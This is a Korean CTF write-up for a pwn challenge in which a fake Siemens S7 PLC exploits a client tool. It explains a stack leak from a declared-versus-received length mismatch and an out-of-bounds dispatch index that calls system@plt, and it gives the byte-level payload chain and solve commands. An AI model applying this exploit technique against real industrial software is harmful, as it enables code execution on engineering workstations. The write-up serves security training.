# The Impostor's Answer (Pwn, id=93)

- 접속: `nc ctf.schlisa.org 32549`
- 결과: **solved** — `LISATHON{th3_cl13nt_trusts_th3_plc}`

## 원리

서버가 클라이언트다. `s7online`(엔지니어 워크스테이션 도구)이 먼저 COTP CR 을 보내고,
우리(가짜 PLC)가 S7 세션 셋업·SZL 응답·블록 업로드 응답을 전부 만들어 주면 그 바이트를
그대로 신뢰한다. 두 가지 결함을 조합한다.

### 1) 업로드 길이 불일치 → 스택 leak

`upload_block()` 은 먼저 "Start upload" 응답의 문자열을 `strtol` 해서 **선언 길이 N** 을
얻는다(0x40..0x2000). 실제 수신 바이트는 별도로 누적해 `src[0x1008]` 스택 버퍼에 넣는다.

```c
v11 = strtol(src);                 // 선언 길이
...
memcpy(&src[v22], &r_data[4], v14);// 실제 수신 (v22 <= 0x1000)
...
// 응답 출력: 선언 길이만큼 src 를 hex dump
while (v11 > v28) printf("%02X ", src[v23]);
...
memcpy(&g[0x40], src, v11);        // 선언 길이만큼 읽음
if (0x40 <= v22 && src[0] == 0x70) list_block(v11);
```

따라서 `N=0x2000` 을 선언하고 실제로는 0x40 바이트만 보내면, hex dump 와 `list_block` 이
`src` 뒤의 **초기화되지 않은 스택**(약 8 KiB)을 읽는다. 여기에는 `upload_block` 자신의
프레임(저장된 반환 주소 `main+0x21a`, `op_none`, `main`, `_start` 포인터)이 들어 있어
PIE 베이스를 계산할 수 있다.

| src 오프셋 | 값 | 의미 |
|---|---|---|
| `0x1048` | `PIE + 0x132a` | `upload_block` 호출 후 `main` 복귀 주소 |
| `0x1050`,`0x1058` | `PIE + 0x1480` | `op_none` |
| `0x10c8` | `PIE + 0x1110` | `main` |
| `0x1188` | `PIE + 0x1390` | `_start` |

(청크 본문은 `u16 BE 길이 | u16 예약 | 데이터` 이고 `memcpy` 는 `+4` 에서 시작한다.)

### 2) 디스패치 테이블 인덱스 OOB → 임의 호출

`list_block()` 은 MC7 프로그램을 `g[0x40]`(런타임 `0x90e0`)에 복사하고, contact
opcode `0x79` 를 만나면 다음 바이트로 함수 포인터 테이블을 인덱싱한다.

```asm
; r13 = 0x90e0 (프로그램), rbx = 오프셋
movzx esi, byte [r13+rbx]        ; opcode == 0x79 ?
movzx eax, byte [rbx+0x90e1]     ; 다음 바이트 = 인덱스
sub   eax, 0x58
movzx eax, al
call  qword [0x90a0 + rax*8]     ; 테이블은 프로그램 버퍼 "앞"에 있음
```

테이블은 8개(0x40바이트)뿐이지만 인덱스는 0..255 이므로, 인덱스 ≥ 8 이면 **프로그램
버퍼 안의 우리 qword** 를 호출 대상으로 쓸 수 있다. 첫 인자는 `0x90e0+0x42` 로,
프로그램 오프셋 0x42 를 가리킨다.

### 3) 체인

```
block[0x40] = 0x79                    ; contact
block[0x41] = 0x70                    ; (0x70-0x58)=0x18 -> 슬롯 오프셋 0x80
block[0x42] = "cat <flag>\0"          ; rdi
block[0x80] = PIE + 0x1070            ; system@plt
```

`system@plt` 를 쓰므로 libc 주소는 필요 없다(라이브 libc 가 달라도 무관). 선언 길이를
블록 전체 길이와 같게 보내면 청크 루프가 바로 종료되어 별도 종료 청크가 필요 없다.

## 재현

```bash
./verify.sh          # docker --network none 로컬 재현 (핸드아웃 placeholder flag)
python3 solve.py remote   # 라이브 1세션: leak -> PIE 계산 -> system("cat /opt/s7/flag.txt")
```

`solve.py` 는 전체 S7 프로토콜(COTP CC → Setup communication → Read SZL → Upload block)을
CPU 입장에서 구현한다. 라이브와 로컬의 차이는 마운트 경로와 명령뿐이다.

## 메모

- 한 연결 안에서 leak 과 공격을 모두 해야 한다(연결마다 프로세스/ASLR 새로 시작).
- 선언 길이 상한 0x2000, 수신 상한 0x1000. leak 은 0x2000 까지 가능.
- `upload_block` 은 OB1/FB1 두 번 호출되며 같은 프레임을 재사용하므로 첫 호출의 leak 이
  두 번째 호출의 초기 스택과 동일하다.
- PIE 참조 6개가 모두 같은 베이스를 주면 신뢰하고 진행한다.
